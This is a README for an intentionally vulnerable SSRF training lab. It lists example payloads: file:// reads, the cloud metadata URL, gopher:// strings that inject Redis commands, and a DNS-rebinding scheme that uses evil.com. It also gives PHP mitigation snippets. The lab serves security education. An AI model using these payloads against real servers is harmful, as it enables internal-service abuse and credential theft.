# 🔓 SSRF Vulnerable Lab

A deliberately vulnerable web application for learning and demonstrating **Server-Side Request Forgery (SSRF)** attack vectors in a safe, controlled environment.

![Status](https://img.shields.io/badge/status-educational-orange)
![License](https://img.shields.io/badge/license-MIT-blue)
![PHP](https://img.shields.io/badge/PHP-7.4-purple)
![Docker](https://img.shields.io/badge/Docker-ready-blue)

---

## 🎯 Purpose

This lab provides hands-on experience with three main SSRF attack techniques:

1. **Basic SSRF** - Unrestricted URL fetching
2. **Gopher Protocol Abuse** - Internal service exploitation via raw TCP
3. **DNS Rebinding** - Time-of-check/time-of-use bypass

Perfect for security training, CTF preparation, and penetration testing education.

---

## 🏗️ Architecture

```
┌─────────────────┐
│   Web Browser   │
└────────┬────────┘
         │ http://localhost:8080
         ▼
┌─────────────────┐      ┌──────────────┐
│   PHP Web App   │◄────►│    Redis     │
│   (Apache)      │      │  (Internal)  │
└─────────────────┘      └──────────────┘
         │
         ▼
    Internal Files
    (local.txt, etc.)
```

---

## 🚀 Quick Start

### Prerequisites

- Docker & Docker Compose installed
- Port 8080 available

### Installation

```bash
# Clone the repository
git clone <your-repo-url>
cd SSRF_Vulnerable_Lab

# Start the lab
docker-compose up -d

# Verify services
docker-compose ps
```

Expected output:
```
NAME                          STATUS
ssrf_vulnerable_lab-redis-1   Up
ssrf_vulnerable_lab-web-1     Up
```

### Access

Open your browser: **http://localhost:8080**

---

## 🧪 Lab Modules

### 1. Basic SSRF (No Filters)

**Endpoint:** `basic_ssrf.php`

**Objective:** Demonstrate unrestricted SSRF capabilities

**Example Payloads:**

```bash
# Read local file
file:///var/www/html/local.txt

# Access external URL
http://example.com

# Internal metadata (cloud environments)
http://169.254.169.254/latest/meta-data/
```

**Learning Outcome:** Understanding how unrestricted URL fetching enables file disclosure and network pivoting.

---

### 2. Gopher Protocol Abuse

**Endpoint:** `gopher_ssrf.php`

**Objective:** Execute Redis commands via raw TCP injection

**Attack Flow:**

```
User Input → Gopher URL → Raw TCP to Redis → Command Execution
```

**Example Payloads:**

#### PING Redis
```
gopher://redis:6379/_%2A1%0D%0A%244%0D%0APING%0D%0A
```

#### SET a Flag
```
gopher://redis:6379/_%2A3%0D%0A%243%0D%0ASET%0D%0A%244%0D%0Aflag%0D%0A%2418%0D%0AHACKED_VIA_GOPHER%0D%0A
```

#### GET the Flag
```
gopher://redis:6379/_%2A2%0D%0A%243%0D%0AGET%0D%0A%244%0D%0Aflag%0D%0A
```

#### Retrieve Server Info
```
gopher://redis:6379/_%2A1%0D%0A%244%0D%0AINFO%0D%0A
```

**Learning Outcome:** How protocol smuggling via gopher:// bypasses HTTP-only restrictions to exploit internal services.

---

### 3. DNS Rebinding

**Endpoint:** `dns_rebinding.php`

**Objective:** Bypass IP blacklist via DNS TTL manipulation

**Attack Concept:**

1. Attacker controls DNS for `evil.com`
2. First resolution: `evil.com` → `1.2.3.4` (allowed IP)
3. App checks IP → passes validation
4. DNS TTL expires, changes to `127.0.0.1`
5. Second fetch → accesses localhost

**Setup Required:**

- External DNS server with low TTL
- Domain pointing to attacker-controlled resolver

**Learning Outcome:** Time-of-check vs time-of-use vulnerabilities in SSRF defenses.

---

## 🛠️ Development

### File Structure

```
SSRF_Vulnerable_Lab/
├── docker-compose.yml          # Service orchestration
├── Dockerfile                  # Web container definition
├── README.md                   # This file
├── POC.md                      # Detailed attack demonstrations
└── www/                        # Web application root
    ├── index.php               # Landing page
    ├── basic_ssrf.php          # Basic SSRF lab
    ├── gopher_ssrf.php         # Protocol abuse lab
    ├── dns_rebinding.php       # DNS rebinding lab
    ├── local.txt               # Test file for disclosure
    ├── assets/
    │   └── css/
    │       └── lab.css         # Modern hacking theme
    └── includes/
        ├── bootstrap.php       # Initialization
        ├── render.php          # View helpers
        └── ssrf_utils.php      # Attack logic utilities
```

### Live Development

Files in `www/` are mounted as a volume - changes appear instantly:

```bash
# Edit a lab page
nano www/gopher_ssrf.php

# Refresh browser - changes visible immediately!
```

### Rebuild After Dockerfile Changes

```bash
docker-compose down
docker-compose up -d --build
```

---

## 🐛 Troubleshooting

### Redis Connection Failed

**Error:** `Connection failed: getaddrinfo failed: Name or service not known`

**Solution:**
```bash
# Verify Redis is running
docker-compose ps

# Check network connectivity
docker-compose exec web php -r "echo @fsockopen('redis', 6379) ? 'OK' : 'FAIL';"

# Restart services
docker-compose restart
```

### Port 8080 Already in Use

```bash
# Change port in docker-compose.yml
ports:
  - "8888:80"  # Use 8888 instead

# Restart
docker-compose up -d
```

### Permission Denied on Files

```bash
# Fix ownership
sudo chown -R $USER:$USER www/

# Fix permissions
chmod -R 755 www/
```

---

## 🔒 Security Warnings

⚠️ **CRITICAL:** This application is **intentionally vulnerable**

- ❌ **DO NOT** deploy to production
- ❌ **DO NOT** expose to the internet
- ✅ Use only in isolated lab environments
- ✅ Run inside Docker containers
- ✅ Destroy after training sessions

---

## 🛡️ Defense Techniques

### Recommended Mitigations

1. **Allowlist Approach**
```php
$allowed_hosts = ['api.example.com', 'cdn.example.com'];
if (!in_array(parse_url($url, PHP_URL_HOST), $allowed_hosts)) {
    die('Host not allowed');
}
```

2. **Protocol Restriction**
```php
$scheme = parse_url($url, PHP_URL_SCHEME);
if (!in_array($scheme, ['http', 'https'])) {
    die('Only HTTP(S) allowed');
}
```

3. **IP Blacklist** (vulnerable to DNS rebinding - use with DNS pinning)
```php
$ip = gethostbyname(parse_url($url, PHP_URL_HOST));
if (ip_in_private_range($ip)) {
    die('Private IP blocked');
}
```

4. **Network Segmentation**
- Deploy web apps in DMZ
- Block egress to internal networks
- Use metadata service firewalls (cloud)

5. **Disable Unnecessary Protocols**
```php
// In php.ini
allow_url_fopen = Off
allow_url_include = Off
```

---

## 📚 Learning Resources

- [OWASP SSRF Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Server_Side_Request_Forgery_Prevention_Cheat_Sheet.html)
- [PortSwigger SSRF](https://portswigger.net/web-security/ssrf)
- [HackerOne SSRF Reports](https://hackerone.com/reports?query=ssrf)

---

## 📖 Presentation Mode

For security trainings and demos, see [`POC.md`](POC.md) for:

- Step-by-step attack walkthroughs
- Copy-paste payloads
- Expected outputs
- Slide deck talking points

---

## 🤝 Contributing

Improvements welcome! Focus areas:

- Additional SSRF vectors (XML external entities, PDF generators, etc.)
- Better visualization of attack chains
- Defensive coding examples
- New internal service targets

---

## 📜 License

MIT License - Educational use only

---

## 👨‍💻 Author

Created for security education and awareness training.

**Disclaimer:** This tool is for authorized testing only. Misuse may violate laws. Use responsibly.

---

## 🎓 Educational Objectives

After completing this lab, students should understand:

✅ How SSRF vulnerabilities arise  
✅ Common attack vectors and payloads  
✅ Protocol abuse techniques  
✅ DNS-based bypass methods  
✅ Proper mitigation strategies  
✅ Defense-in-depth principles  

---

**Happy (Ethical) Hacking! 🔐**